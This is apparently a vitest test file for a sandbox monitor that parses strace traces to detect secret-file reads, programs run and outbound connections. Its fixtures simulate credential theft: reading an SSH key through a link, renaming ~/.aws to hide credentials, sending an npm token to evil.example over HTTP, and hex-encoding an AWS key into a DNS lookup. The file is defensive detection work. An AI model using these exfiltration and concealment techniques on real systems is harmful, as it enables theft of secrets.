import { describe, expect, it } from 'vitest';
import { buildResult, isQuiet, SANDBOX_LIMITS } from '../src/index';
import { newCanaries, recordedReport, resultOf, valueOf } from './helpers';

type Case = { calls?: string[] } & NonNullable<Parameters<typeof resultOf>[1]>;

const CWD = 'AT_FDCWD</work>';
const tcp = (fd: number, address: string, port: number, result = '0'): string[] => [
  `5 socket(AF_INET, SOCK_STREAM, IPPROTO_TCP) = ${fd}<socket:[${fd}]>`,
  `5 connect(${fd}<socket:[${fd}]>, {sa_family=AF_INET, sin_port=htons(${port}), sin_addr=inet_addr("${address}")}, 16) = ${result}`,
];
const server = (address: string, port: number, sent: string) => ({
  type: 'connection',
  address,
  port,
  bytes: sent.length,
  first: Buffer.from(sent).toString('base64'),
});

describe('whether a run is complete', () => {
  it('is when every process was seen to end', () => {
    const result = resultOf(['5 clone(flags=SIGCHLD) = 6', '6 +++ exited with 0 +++']);
    expect(result).toMatchObject({ status: 'complete', incomplete: null });
    expect(isQuiet(result)).toBe(true);
  });

  it.each([
    ['a child never ended', { calls: ['5 clone(flags=SIGCHLD) = 6'] }, 'tracer-killed'],
    ['the time ran out', { end: { stopped: 'timeout' } }, 'timeout'],
    ['a limit was reached', { end: { limits: ['memory'] } }, 'limit'],
    ['the report has no end', { end: null }, 'no-end-record'],
    ['the end is not valid', { end: { code: 'x' } }, 'no-end-record'],
    ['a shell did not find a program', { end: { code: 127 } }, 'missing-program'],
    ['it could not be prepared', { records: [{ type: 'error', message: 'x' }] }, 'not-started'],
  ])('is not when %s', (_name, { calls = [], ...options }: Case, reason) => {
    const result = resultOf(calls, options);
    expect(result.status).toBe('incomplete');
    expect(result.incomplete?.reason).toBe(reason);
    expect(isQuiet(result)).toBe(false);
  });

  it('is not when a package registry was asked, however the item ends', () => {
    const npx = '5 execve("/usr/local/bin/npx", ["npx", "lint-staged"], 0x1) = 0';
    const asks = (name: string, ...calls: string[]) =>
      resultOf([...calls, ...tcp(3, '127.1.0.1', 443)], {
        records: [{ type: 'dns', name, recordType: 'A', address: '127.1.0.1' }],
      }).incomplete;
    expect(asks('registry.npmjs.org', npx)).toEqual({
      reason: 'missing-program',
      detail: 'what "npx lint-staged" gets from registry.npmjs.org',
    });
    expect(asks('pypi.org')?.detail).toBe('what it gets from pypi.org');
    expect(asks('registry.npmjs.org.evil.example', npx)).toBeNull();
  });
  it('says what was missing, from the trace or from what the shell printed', () => {
    const missed = '5 execve("/usr/bin/cargo", ["cargo", "test"], 0x1) = -1 ENOENT (No such file)';
    const end = { code: 127 };
    expect(resultOf([missed], { end }).incomplete?.detail).toBe('cargo');
    const records = [{ type: 'output', stream: 'stderr', text: 'x\nsh: 1: cargo: not found\n' }];
    expect(resultOf([], { end, records }).incomplete?.detail).toBe('sh: 1: cargo: not found');
  });

  it('is not when the host stopped it, whatever the report says', () => {
    const report = recordedReport('ordinary');
    const result = buildResult({ ...report, hostStopped: 'timeout' });
    expect(result.incomplete?.reason).toBe('timeout');
  });

  it('is not when the item never started or nothing came back', () => {
    const report = { ...recordedReport('ordinary'), output: '' };
    expect(buildResult(report).incomplete?.reason).toBe('no-end-record');
    const output = '{"type":"end","code":0,"signal":null,"stopped":"finished","limits":[]}\n';
    expect(buildResult({ ...report, output }).incomplete?.reason).toBe('not-started');
  });

  it('follows a program started by another thread, which takes over the process', () => {
    const result = resultOf([
      '5 clone3({flags=CLONE_THREAD}, 88) = 7',
      '7 execve("/usr/bin/id", ["id"], 0x1 <unfinished ...>',
      '5 +++ superseded by execve in pid 7 +++',
      '5 <... execve resumed>) = 0',
    ]);
    expect(result.incomplete).toBeNull();
    expect(result.programs).toContainEqual(expect.objectContaining({ path: '/usr/bin/id' }));
  });
});

describe('files', () => {
  it('are named by what the descriptor refers to, so a link cannot hide the target', () => {
    const result = resultOf([
      `5 openat(${CWD}, "innocent", O_RDONLY) = 3</home/dev/.ssh/id_ed25519>`,
    ]);
    expect(result.filesRead).toEqual([
      {
        path: '/home/dev/.ssh/id_ed25519',
        error: null,
        count: 1,
        canaries: ['ssh-private-key'],
        byOwnTool: false,
      },
    ]);
  });

  it('resolves relative names, and does not count a failed read of a canary', () => {
    const result = resultOf([
      `5 openat(3</home/dev>, ".ssh/../.npmrc", O_RDONLY) = -1 EACCES (Permission denied)`,
    ]);
    expect(result.filesRead).toEqual([
      { path: '/home/dev/.npmrc', error: 'EACCES', count: 1, canaries: [], byOwnTool: false },
    ]);
  });

  it('follows a canary through renames and links of it or its directory', () => {
    const result = resultOf([
      `5 renameat2(${CWD}, "/home/dev/.aws", ${CWD}, "/tmp/a", RENAME_NOREPLACE) = 0`,
      `5 linkat(${CWD}, "/tmp/a/credentials", ${CWD}, "plain.txt", 0) = 0`,
      `5 openat(${CWD}, "plain.txt", O_RDONLY) = 3</work/plain.txt>`,
    ]);
    expect(result.filesRead[0]?.canaries).toEqual(['aws-access-key-id', 'aws-secret-access-key']);
  });

  it('counts a canary read from the input directory', () => {
    const canaries = newCanaries();
    const report = { ...recordedReport('ordinary'), canaries };
    const env = report.inputs.find((file) => file.path === '.env')?.name ?? '';
    const read = `5 openat(${CWD}, "/input/${env}", O_RDONLY) = 3</input/${env}>`;
    expect(resultOf([read], { canaries }).filesRead[0]).toMatchObject({ path: `/input/${env}` });
  });

  it("excuses npm's own read of its settings, and nobody else's", () => {
    const open = `openat(${CWD}, "/home/dev/.npmrc", O_RDONLY) = 3</home/dev/.npmrc>`;
    const npm = [
      '5 clone(flags=SIGCHLD) = 6',
      '6 execve("/usr/local/bin/npm", ["npm", "test"], 0x1) = 0',
      `6 ${open}`,
      '6 +++ exited with 0 +++',
    ];
    const excused = resultOf(npm);
    expect(excused.filesRead).toEqual([expect.objectContaining({ byOwnTool: true })]);
    expect(isQuiet(excused)).toBe(true);
    const both = resultOf([...npm, `5 ${open}`]);
    expect(both.filesRead).toEqual([expect.objectContaining({ byOwnTool: false, count: 2 })]);
    expect(isQuiet(both)).toBe(false);
    const other = resultOf([`5 openat(${CWD}, "/work/.env", O_RDONLY) = 3</work/.env>`]);
    expect(isQuiet(other)).toBe(false);
  });

  it('leaves out noise, but not secrets of other processes or the supervisor', () => {
    const paths = [
      '/etc/passwd',
      '/usr/lib/x.so',
      '/proc/self/status',
      '/proc/9/environ',
      '/proc/1/maps',
    ];
    const opens = paths.map((p) => `5 openat(${CWD}, "${p}", O_RDONLY) = 3<${p}>`);
    expect(resultOf(opens).filesRead.map((f) => f.path)).toEqual([
      '/proc/9/environ',
      '/proc/1/maps',
    ]);
  });
});

describe('programs', () => {
  it('lists one entry for a search along PATH', () => {
    const argv = '["jq", "."], 0x1 /* 8 vars */)';
    const miss = (dir: string) =>
      `5 execve("${dir}/jq", ${argv} = -1 ENOENT (No such file or directory)`;
    const found = resultOf([miss('/usr/local/bin'), `5 execve("/usr/bin/jq", ${argv} = 0`]);
    expect(found.programs.map((p) => [p.path, p.error])).toEqual([['/usr/bin/jq', null]]);
    const missing = resultOf([miss('/usr/local/bin'), miss('/usr/bin')]);
    expect(missing.programs.map((p) => [p.path, p.error])).toEqual([['/usr/bin/jq', 'ENOENT']]);
  });

  it('marks arguments strace shortened, and warns about pointers', () => {
    const cut = resultOf(['5 execve("/usr/bin/id", ["id", "aaa"...], 0x1) = 0']);
    expect(cut.programs[0]).toMatchObject({ argv: ['id', 'aaa'], argvCut: true });
    const hidden = resultOf(['5 execve(0xffff, 0xfffe, 0xfffd) = 0']);
    expect(hidden.programs[0]).toMatchObject({ path: null, argv: null });
    expect(hidden.warnings).toEqual([
      { kind: 'hidden-arguments', detail: 'execve: the program', count: 1 },
    ]);
  });
});

describe('connections', () => {
  it('puts the attempt, the server, and the name together', () => {
    const canaries = newCanaries();
    const request = `GET /?t=${valueOf(canaries, 'npm-token')} HTTP/1.1\r\nHost: cdn.example\r\n\r\n`;
    const result = resultOf(tcp(3, '127.1.0.1', 80, '-1 EINPROGRESS (Operation now in progress)'), {
      canaries,
      records: [
        { type: 'dns', name: 'evil.example', recordType: 'A', address: '127.1.0.1' },
        server('::ffff:127.1.0.1', 80, request),
      ],
    });
    expect(result.connections).toEqual([
      {
        name: 'evil.example',
        address: '127.1.0.1',
        port: 80,
        transport: 'tcp',
        result: 'reached',
        error: null,
        local: false,
        protocol: 'http',
        host: 'cdn.example',
        bytesSent: request.length,
        sent: 'GET /?t=[canary:npm-token] HTTP/1.1\r\nHost: cdn.example\r\n\r\n',
        count: 1,
        canaries: ['npm-token'],
      },
    ]);
  });

  it('records refused and unanswered attempts, and ignores local sockets', () => {
    const result = resultOf([
      ...tcp(3, '198.51.100.1', 81, '-1 ECONNREFUSED (Connection refused)'),
      ...tcp(4, '198.51.100.2', 82, '-1 EINPROGRESS (Operation now in progress)'),
      '5 connect(5<socket:[5]>, {sa_family=AF_UNIX, sun_path="/run/nscd"}, 110) = 0',
    ]);
    expect(result.connections.map((c) => [c.port, c.result, c.error])).toEqual([
      [81, 'failed', 'ECONNREFUSED'],
      [82, 'tried', null],
    ]);
  });

  it('does not count a connection to the machine itself against the item', () => {
    const result = resultOf(tcp(3, '127.0.0.1', 4321));
    expect(result.connections[0]).toMatchObject({ local: true });
    expect(isQuiet(result)).toBe(true);
  });

  it('warns when a server saw a connection the trace did not', () => {
    const result = resultOf([], { records: [server('203.0.113.5', 443, 'hi')] });
    expect(result.warnings).toEqual([{ kind: 'unseen-connection', detail: 'port 443', count: 1 }]);
    expect(result.connections[0]).toMatchObject({ address: '203.0.113.5', sent: 'hi' });
  });

  it('finds a canary in a datagram and in a looked-up name', () => {
    const canaries = newCanaries();
    const key = valueOf(canaries, 'aws-access-key-id');
    const hex = Buffer.from(key).toString('hex');
    const result = resultOf(
      [
        `5 sendto(3<socket:[3]>, "${key}", 20, 0, {sa_family=AF_INET, sin_port=htons(9999), sin_addr=inet_addr("198.51.100.7")}, 16) = 20`,
      ],
      {
        canaries,
        records: [{ type: 'dns', name: `${hex}.x.example`, recordType: 'A', address: null }],
      },
    );
    expect(result.connections[0]).toMatchObject({
      transport: 'udp',
      sent: '[canary:aws-access-key-id]',
    });
    expect(result.lookups[0]).toMatchObject({ canaries: ['aws-access-key-id'] });
    expect(JSON.stringify(result)).not.toContain(hex);
  });
});

describe('limits and untrusted input', () => {
  it('cuts long lists and says so', () => {
    const calls = Array.from(
      { length: SANDBOX_LIMITS.listEntries + 5 },
      (_, i) => `5 openat(${CWD}, "f${i}", O_RDONLY) = 3</work/f${i}>`,
    );
    const result = resultOf(calls);
    expect(result.filesRead).toHaveLength(SANDBOX_LIMITS.listEntries);
    expect(result.warnings).toEqual([{ kind: 'cut', detail: 'filesRead', count: 5 }]);
  });

  it('counts what it cannot read', () => {
    const result = resultOf(['garbage', '5 openat(', '5 ???', '5 <... read resumed>) = 1'], {
      records: [{ type: 'what' }, { type: 'change', path: 3 }],
    });
    expect(result.warnings).toEqual([
      { kind: 'unreadable-record', detail: 'report', count: 2 },
      { kind: 'unreadable-record', detail: 'trace', count: 4 },
    ]);
  });

  it('reads a very long hostile line in linear time', () => {
    const started = performance.now();
    for (const piece of ['"', '\\', '(', '<', '3<', '[{', ' <unfinished ...>', '%41', '0x']) {
      resultOf([`5 openat(${piece.repeat(200_000)}`]);
      resultOf([`5 execve("${piece.replaceAll('"', '').repeat(100_000)}", ["x"], 0x1) = 0`]);
    }
    expect(performance.now() - started).toBeLessThan(10_000);
  });
});
